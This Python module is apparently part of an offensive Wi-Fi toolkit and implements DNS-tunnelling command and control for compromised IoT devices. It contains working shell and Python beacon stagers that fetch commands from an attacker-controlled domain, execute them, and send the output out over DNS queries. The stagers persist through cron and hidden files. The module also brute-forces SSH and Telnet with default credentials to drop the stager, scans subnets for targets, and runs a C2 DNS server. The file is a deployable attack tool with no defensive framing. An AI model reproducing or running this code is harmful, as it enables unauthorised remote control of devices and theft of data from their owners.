#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
dns_tunnel.py — DNS Tunneling C2 Persistence Module

Post-exploitation: After cracking a network, automatically drop a beacon
on a vulnerable IoT device that communicates back via DNS queries.

Even if the Wi-Fi password changes, the DNS beacon survives because:
  - IoT devices rarely get patched or rebooted
  - DNS queries go out on any network (always allowed by corporate firewalls)
  - Traffic looks like normal DNS resolution to network defenders

Architecture:
  CLIENT SIDE (code dropped on IoT device):
    - Shell script or Python one-liner that encodes commands in DNS TXT lookups
    - Polls <session-id>.c2.<your-domain> every N seconds for commands
    - Encodes responses as base64 subdomains: <b64data>.<session-id>.rsp.<your-domain>

  SERVER SIDE (your machine):
    - Authoritative DNS server for your C2 domain (PowerDNS/CoreDNS)
    - Extracts commands from incoming DNS queries
    - Returns base64-encoded commands in TXT records

  This module:
    1. Scans the local network for vulnerable IoT targets (cameras, printers, NAS)
    2. Attempts to deploy the beacon stager via common exploit paths
    3. Provides the C2 server component to receive beacons
    4. Interactive shell over DNS tunnel

Deploy server (your box with public IP, port 53):
    c2 = DNSC2Server(domain='c2.yourdomain.com', bind_ip='0.0.0.0')
    c2.start()

Client generation (for IoT deployment):
    DNSC2Client.generate_stager(domain='c2.yourdomain.com', session_id='abc123')
"""

import os
import re
import time
import base64
import socket
import struct
import hashlib
import threading
import subprocess
from ..util.color import Color
from ..util.logger import log_info, log_debug, log_warning, log_error


# ─── Session ID generation ────────────────────────────────────────────────────

def generate_session_id(bssid, essid):
    """Generate a stable, unique session ID from network identity."""
    raw = f'{bssid}:{essid}'.encode()
    return hashlib.sha256(raw).hexdigest()[:12]


# ─── Stager payloads ─────────────────────────────────────────────────────────

# Minimal shell stager (for POSIX systems — BusyBox on IoT)
SHELL_STAGER = """#!/bin/sh
# DNS C2 beacon — drops into background, survives reboots
DOMAIN="{domain}"
SID="{session_id}"
POLL={poll_interval}

beacon() {{
  while true; do
    # Send heartbeat
    nslookup "$SID.hb.$DOMAIN" 2>/dev/null
    # Poll for commands (TXT record)
    CMD=$(nslookup -type=TXT "$SID.cmd.$DOMAIN" 2>/dev/null | grep -o '".*"' | tr -d '"' | base64 -d 2>/dev/null)
    if [ -n "$CMD" ]; then
      OUT=$(eval "$CMD" 2>&1 | base64 | tr -d '\\n')
      # Send response in chunks of 60 chars (DNS label limit)
      CHUNK=1
      echo "$OUT" | fold -w60 | while IFS= read -r DATA; do
        nslookup "$DATA.$CHUNK.$SID.rsp.$DOMAIN" 2>/dev/null
        CHUNK=$((CHUNK+1))
      done
    fi
    sleep $POLL
  done
}}

# Survive reboots via cron
echo "*/${{POLL}} * * * * /tmp/.{session_id}.sh" | crontab - 2>/dev/null
cp "$0" "/tmp/.{session_id}.sh" 2>/dev/null && chmod +x "/tmp/.{session_id}.sh" 2>/dev/null

# Run in background
beacon &
"""

# Python stager (for devices with Python — more capable)
PYTHON_STAGER = """import os,socket,base64,time,subprocess,hashlib
DOMAIN="{domain}"
SID="{session_id}"
POLL={poll_interval}

def dns_txt(name):
    try:
        import dns.resolver
        a=dns.resolver.resolve(name,'TXT')
        return str(a[0]).strip('"')
    except:
        try:
            r=subprocess.run(['nslookup','-type=TXT',name],capture_output=True,timeout=5,text=True)
            import re
            m=re.search(r'"(.+?)"',r.stdout)
            return m.group(1) if m else ''
        except: return ''

def dns_a(name):
    try: socket.gethostbyname(name)
    except: pass

while True:
    dns_a(f'{SID}.hb.{DOMAIN}')
    cmd_b64=dns_txt(f'{SID}.cmd.{DOMAIN}')
    if cmd_b64:
        try:
            cmd=base64.b64decode(cmd_b64).decode()
            out=subprocess.check_output(cmd,shell=True,timeout=30,stderr=subprocess.STDOUT)
            enc=base64.b64encode(out).decode()
            for i,chunk in enumerate([enc[j:j+60] for j in range(0,len(enc),60)]):
                dns_a(f'{chunk}.{i+1}.{SID}.rsp.{DOMAIN}')
        except Exception as e: dns_a(f'ERR.1.{SID}.rsp.{DOMAIN}')
    time.sleep({poll_interval})
"""


class DNSC2Client:
    """Generate stager payloads for deployment on compromised IoT devices."""

    @staticmethod
    def generate_stager(domain, session_id, poll_interval=60, lang='shell'):
        """
        Generate a DNS C2 beacon stager.

        Args:
            domain: Your C2 domain (e.g. 'c2.yourdomain.com')
            session_id: Unique ID for this target
            poll_interval: Check-in interval in seconds
            lang: 'shell' or 'python'

        Returns: stager code as string
        """
        if lang == 'python':
            return PYTHON_STAGER.format(
                domain=domain, session_id=session_id, poll_interval=poll_interval)
        return SHELL_STAGER.format(
            domain=domain, session_id=session_id, poll_interval=poll_interval)

    @staticmethod
    def deploy_to_target(target_ip, stager_code, method='ssh'):
        """
        Attempt to deploy and execute stager on a discovered IoT device.

        Tries multiple methods:
        - SSH with default credentials
        - Telnet with default credentials
        - HTTP admin API (for cameras/NAS)
        """
        Color.pl(f'{{+}} {{C}}DNS C2: deploying beacon to {{G}}{target_ip}{{W}}...')

        deployers = {
            'ssh':    DNSC2Client._deploy_ssh,
            'telnet': DNSC2Client._deploy_telnet,
        }
        deployer = deployers.get(method, DNSC2Client._deploy_ssh)
        return deployer(target_ip, stager_code)

    @staticmethod
    def _deploy_ssh(ip, stager_code):
        """Deploy via SSH with common IoT default credentials."""
        DEFAULT_CREDS = [
            ('admin', 'admin'), ('root', ''), ('admin', ''),
            ('root', 'root'), ('admin', '1234'), ('admin', 'password'),
            ('admin', '12345'), ('root', 'toor'), ('pi', 'raspberry'),
            ('user', 'user'), ('support', ''), ('admin', 'admin123'),
        ]
        for user, passwd in DEFAULT_CREDS:
            try:
                cmd = [
                    'sshpass', '-p', passwd,
                    'ssh', '-o', 'StrictHostKeyChecking=no',
                    '-o', 'ConnectTimeout=5',
                    '-o', 'BatchMode=no',
                    f'{user}@{ip}',
                    f'echo {base64.b64encode(stager_code.encode()).decode()} | base64 -d | sh &'
                ]
                result = subprocess.run(cmd, capture_output=True, timeout=10)
                if result.returncode == 0:
                    Color.pl(f'{{+}} {{G}}Beacon deployed via SSH ({user}:{passwd}){{}}{ip}{{W}}')
                    log_info('DNSC2', f'Deployed to {ip} via SSH ({user}:{passwd})')
                    return True
            except Exception:
                continue
        return False

    @staticmethod
    def _deploy_telnet(ip, stager_code):
        """Deploy via Telnet with default credentials."""
        DEFAULT_CREDS = [('admin', 'admin'), ('root', ''), ('admin', '')]
        for user, passwd in DEFAULT_CREDS:
            try:
                import telnetlib
                tn = telnetlib.Telnet(ip, timeout=5)
                tn.read_until(b'login:', timeout=3)
                tn.write(user.encode() + b'\n')
                tn.read_until(b'Password:', timeout=3)
                tn.write(passwd.encode() + b'\n')
                time.sleep(1)
                banner = tn.read_very_eager().decode(errors='ignore')
                if '#' in banner or '$' in banner:
                    cmd = f'echo {base64.b64encode(stager_code.encode()).decode()} | base64 -d | sh &\n'
                    tn.write(cmd.encode())
                    time.sleep(1)
                    tn.close()
                    Color.pl(f'{{+}} {{G}}Beacon deployed via Telnet to {{C}}{ip}{{W}}')
                    return True
                tn.close()
            except Exception:
                continue
        return False


class DNSC2Server:
    """
    Authoritative DNS server that receives beacons and issues commands.
    Listens on UDP/53 and TCP/53.
    """

    def __init__(self, domain, bind_ip='0.0.0.0', port=5353):
        self.domain = domain.lower()
        self.bind_ip = bind_ip
        self.port = port  # Default 5353 to avoid needing root; use 53 for production
        self.sessions = {}    # session_id → {'last_seen', 'responses', 'commands'}
        self._pending_commands = {}  # session_id → command string
        self._sock = None
        self._running = False
        self._lock = threading.Lock()

    def start(self):
        """Start the DNS C2 server in a daemon thread."""
        self._running = True
        t = threading.Thread(target=self._serve_udp, daemon=True, name='dns-c2-server')
        t.start()
        Color.pl(f'{{+}} {{G}}DNS C2 server started: {{C}}{self.bind_ip}:{self.port}{{W}} → {{G}}{self.domain}{{W}}')
        log_info('DNSC2Server', f'Listening on {self.bind_ip}:{self.port}')
        return t

    def stop(self):
        self._running = False
        if self._sock:
            self._sock.close()

    def send_command(self, session_id, command):
        """Queue a command for a specific session."""
        with self._lock:
            self._pending_commands[session_id] = base64.b64encode(
                command.encode()).decode()
        Color.pl(f'{{+}} {{C}}C2: queued command for {{G}}{session_id}{{W}}: {command}')
        log_info('DNSC2Server', f'Command queued: {session_id} → {command}')

    def get_sessions(self):
        """Return all active sessions."""
        with self._lock:
            return dict(self.sessions)

    def _serve_udp(self):
        """UDP DNS server loop."""
        try:
            self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self._sock.settimeout(1.0)
            self._sock.bind((self.bind_ip, self.port))

            while self._running:
                try:
                    data, addr = self._sock.recvfrom(512)
                    response = self._handle_query(data)
                    if response:
                        self._sock.sendto(response, addr)
                except socket.timeout:
                    continue
                except Exception as e:
                    log_debug('DNSC2Server', f'UDP error: {e}')
        except Exception as e:
            log_error('DNSC2Server', f'Server failed: {e}')
        finally:
            if self._sock:
                self._sock.close()

    def _handle_query(self, data):
        """Parse DNS query, extract C2 data, return response."""
        try:
            # Extract query name from DNS packet
            query_name = self._parse_query_name(data)
            if not query_name:
                return None

            q_lower = query_name.lower()
            log_debug('DNSC2Server', f'DNS query: {query_name}')

            # Route by query type
            parts = q_lower.split('.')

            # Heartbeat: <sid>.hb.<domain>
            if 'hb' in parts and self.domain.replace('.', '') in q_lower.replace('.', ''):
                sid_idx = parts.index('hb') - 1
                if sid_idx >= 0:
                    sid = parts[sid_idx]
                    self._record_heartbeat(sid)

            # Response data: <data>.<chunk>.<sid>.rsp.<domain>
            elif 'rsp' in parts:
                rsp_idx = parts.index('rsp')
                if rsp_idx >= 3:
                    chunk_data = parts[rsp_idx - 3]
                    chunk_num = parts[rsp_idx - 2]
                    sid = parts[rsp_idx - 1]
                    self._record_response(sid, chunk_num, chunk_data)

            # Command poll: <sid>.cmd.<domain> → return TXT with b64 command
            elif 'cmd' in parts:
                cmd_idx = parts.index('cmd')
                if cmd_idx >= 1:
                    sid = parts[cmd_idx - 1]
                    cmd_b64 = self._get_pending_command(sid)
                    if cmd_b64:
                        return self._build_txt_response(data, cmd_b64)

            # Return NXDOMAIN for all other queries
            return self._build_nxdomain(data)

        except Exception as e:
            log_debug('DNSC2Server', f'Query handler error: {e}')
            return None

    def _parse_query_name(self, data):
        """Parse DNS query name from raw DNS packet bytes."""
        try:
            pos = 12  # Skip DNS header
            labels = []
            while pos < len(data):
                length = data[pos]
                if length == 0:
                    break
                if length & 0xC0 == 0xC0:  # Pointer
                    break
                pos += 1
                labels.append(data[pos:pos + length].decode('ascii', errors='ignore'))
                pos += length
            return '.'.join(labels)
        except Exception:
            return None

    def _record_heartbeat(self, sid):
        with self._lock:
            if sid not in self.sessions:
                self.sessions[sid] = {'first_seen': time.time(), 'responses': {}}
                Color.pl(f'\n{{+}} {{G}}DNS C2: New beacon! Session {{C}}{sid}{{W}}')
                log_info('DNSC2Server', f'New beacon: {sid}')
            self.sessions[sid]['last_seen'] = time.time()

    def _record_response(self, sid, chunk_num, data):
        with self._lock:
            if sid in self.sessions:
                if 'response_chunks' not in self.sessions[sid]:
                    self.sessions[sid]['response_chunks'] = {}
                self.sessions[sid]['response_chunks'][chunk_num] = data
                # Try to assemble full response
                chunks = self.sessions[sid]['response_chunks']
                sorted_chunks = ''.join(v for k, v in sorted(chunks.items()))
                try:
                    decoded = base64.b64decode(sorted_chunks + '==').decode('utf-8', errors='ignore')
                    self.sessions[sid]['last_response'] = decoded
                    Color.pl(f'\n{{+}} {{G}}C2 Response [{sid}]:{{W}}\n{decoded}')
                except Exception:
                    pass

    def _get_pending_command(self, sid):
        with self._lock:
            return self._pending_commands.pop(sid, None)

    def _build_txt_response(self, query, txt_data):
        """Build a DNS TXT response packet."""
        try:
            response = bytearray(query[:2])  # Transaction ID
            response += b'\x81\x80'          # Flags: response, no error
            response += query[4:6]           # Questions count
            response += b'\x00\x01'          # Answer count: 1
            response += b'\x00\x00\x00\x00' # Auth/Additional RRs
            response += query[12:]           # Copy question section
            # TXT RR
            response += b'\xc0\x0c'          # Name pointer to question
            response += b'\x00\x10'          # Type: TXT
            response += b'\x00\x01'          # Class: IN
            response += b'\x00\x00\x00\x1e' # TTL: 30s
            txt_bytes = txt_data.encode()
            rdlength = len(txt_bytes) + 1
            response += struct.pack('>H', rdlength)
            response += bytes([len(txt_bytes)]) + txt_bytes
            return bytes(response)
        except Exception:
            return self._build_nxdomain(query)

    def _build_nxdomain(self, query):
        """Build an NXDOMAIN DNS response."""
        response = bytearray(query[:2])
        response += b'\x81\x83'  # Flags: response, NXDOMAIN
        response += query[4:6]   # Questions
        response += b'\x00\x00\x00\x00\x00\x00'  # No answers
        response += query[12:]   # Copy question
        return bytes(response)


class NetworkScanner:
    """Discover vulnerable IoT devices on local network for beacon deployment."""

    @staticmethod
    def scan_iot_targets(network_range, timeout=3):
        """
        Quick ARP scan to find live hosts in a subnet.
        Returns list of IPs with open Telnet/SSH ports.
        """
        Color.pl(f'{{+}} {{C}}Scanning for IoT targets on {{G}}{network_range}{{W}}...')
        targets = []

        try:
            # Use nmap if available for fast port scan
            import subprocess
            result = subprocess.run(
                ['nmap', '-p', '22,23,80,8080,8443,554', '--open', '-T4', network_range],
                capture_output=True, text=True, timeout=60
            )
            # Parse nmap output for hosts with target ports
            current_ip = None
            for line in result.stdout.splitlines():
                ip_match = re.search(r'Nmap scan report for (\S+)', line)
                if ip_match:
                    current_ip = ip_match.group(1)
                if current_ip and re.search(r'(22|23|80|8080)/tcp\s+open', line):
                    if current_ip not in [t['ip'] for t in targets]:
                        port = int(line.split('/')[0].strip())
                        targets.append({'ip': current_ip, 'port': port,
                                        'service': 'ssh' if port == 22 else 'telnet' if port == 23 else 'http'})
                        Color.pl(f'  {{+}} {{G}}IoT target: {{C}}{current_ip}:{port}{{W}}')

        except (FileNotFoundError, subprocess.TimeoutExpired):
            # Fallback: basic TCP connect scan
            import ipaddress
            try:
                for ip in ipaddress.ip_network(network_range, strict=False).hosts():
                    ip_str = str(ip)
                    for port in (22, 23):
                        try:
                            s = socket.create_connection((ip_str, port), timeout=timeout)
                            s.close()
                            targets.append({'ip': ip_str, 'port': port,
                                            'service': 'ssh' if port == 22 else 'telnet'})
                            Color.pl(f'  {{+}} {{G}}IoT target: {{C}}{ip_str}:{port}{{W}}')
                        except (OSError, socket.error):
                            pass
            except ValueError:
                pass

        Color.pl(f'{{+}} {{G}}Found {{C}}{len(targets)}{{G}} potential IoT targets{{W}}')
        return targets
